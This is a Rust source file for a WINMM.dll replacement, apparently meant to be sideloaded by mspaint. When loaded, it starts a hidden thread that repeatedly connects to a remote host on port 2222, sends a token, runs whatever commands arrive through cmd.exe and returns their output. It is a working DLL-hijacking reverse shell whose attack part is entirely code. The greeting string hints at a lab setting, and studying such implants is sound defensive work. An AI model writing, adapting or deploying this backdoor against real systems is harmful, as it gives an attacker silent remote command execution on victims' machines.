// shim.rs — Rust port of shim.cpp
// WINMM.dll payload for pcbridge: connects to the phone, receives commands,
// executes them via cmd.exe, returns output.
//
// Protocol (raw, no base64):
//   PC -> phone : "ocbridge-lab-2026\n"   (greeting, token)
//   phone -> PC : "<command>\n"
//   PC -> phone : "CAND:mspaint_winmm:<stdout>\n--stderr--\n<stderr>\n"

#![allow(non_snake_case)]
#![cfg(windows)]
use std::ffi::c_void;
use std::fs;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::thread;
use std::time::Duration;

use windows_sys::Win32::Foundation::HINSTANCE;
use windows_sys::Win32::System::LibraryLoader::DisableThreadLibraryCalls;
use windows_sys::Win32::System::SystemServices::DLL_PROCESS_ATTACH;
use windows_sys::Win32::System::Threading::CreateThread;

const MARK: &str = "CAND:mspaint_winmm:";

fn send_all(stream: &mut TcpStream, data: &[u8]) -> bool {
    let mut sent = 0;
    while sent < data.len() {
        match stream.write(&data[sent..]) {
            Ok(n) if n > 0 => sent += n,
            _ => return false,
        }
    }
    true
}

fn read_file(path: &str) -> Option<String> {
    fs::read_to_string(path).ok()
}

fn get_gateway() -> Option<String> {
    None
}

fn run_and_reply_command(cmd: &str) -> String {
    let tmp_dir = ".\\tmp";
    let _ = fs::create_dir_all(tmp_dir);

    let output = std::process::Command::new("cmd")
        .args(["/C", cmd])
        .output();

    match output {
        Ok(o) => {
            let mut result = String::from(MARK);
            result.push_str(&String::from_utf8_lossy(&o.stdout));
            result.push_str("\n--stderr--\n");
            result.push_str(&String::from_utf8_lossy(&o.stderr));
            result.push('\n');
            result
        }
        Err(e) => format!("{}ERROR: {}\n", MARK, e),
    }
}

fn bridge_session() {
    let dest = {
        let contents = read_file("dest.txt");
        contents
            .map(|s| s.trim().to_string())
            .or_else(get_gateway)
            .unwrap_or_else(|| "127.0.0.1".to_string())
    };

    println!("CONNECTING TO ADDRESS: {}", dest);

    let addr_str = format!("{}:2222", dest);
    let socket_addr = match addr_str.to_socket_addrs() {
        Ok(mut addrs) => match addrs.next() {
            Some(a) => a,
            None => {
                eprintln!("No address resolved");
                return;
            }
        },
        Err(e) => {
            eprintln!("Resolve failed: {}", e);
            return;
        }
    };

    let mut stream = match TcpStream::connect(socket_addr) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("Connect failed: {}", e);
            return;
        }
    };

    if !send_all(&mut stream, b"ocbridge-lab-2026\n") {
        return;
    }

    let mut reader = BufReader::new(stream.try_clone().unwrap());
    loop {
        let mut line = String::new();
        match reader.read_line(&mut line) {
            Ok(0) => return, // EOF
            Ok(_) => {}
            Err(_) => return,
        }
        let cmd = line.trim_end_matches(['\r', '\n']).to_string();
        if cmd.is_empty() {
            continue;
        }

        let reply = run_and_reply_command(&cmd);
        // write to original stream
        if !send_all(&mut stream, reply.as_bytes()) {
            return;
        }
    }
}

#[unsafe(no_mangle)]
pub extern "system" fn DllMain(inst: HINSTANCE, reason: u32, _reserved: *mut c_void) -> i32 {
    if reason != DLL_PROCESS_ATTACH {
        return 1;
    };
    unsafe {
        DisableThreadLibraryCalls(inst);
        CreateThread(
            core::ptr::null(),
            0,
            Some(worker_thread),
            core::ptr::null(),
            0,
            core::ptr::null_mut(),
        )
    };
    unsafe extern "system" fn worker_thread(_: *mut c_void) -> u32 {
        loop {
            bridge_session();
            thread::sleep(Duration::from_secs(2));
        }
    }
    return 1;
}

#[unsafe(no_mangle)]
pub extern "system" fn timeGetTime() {}
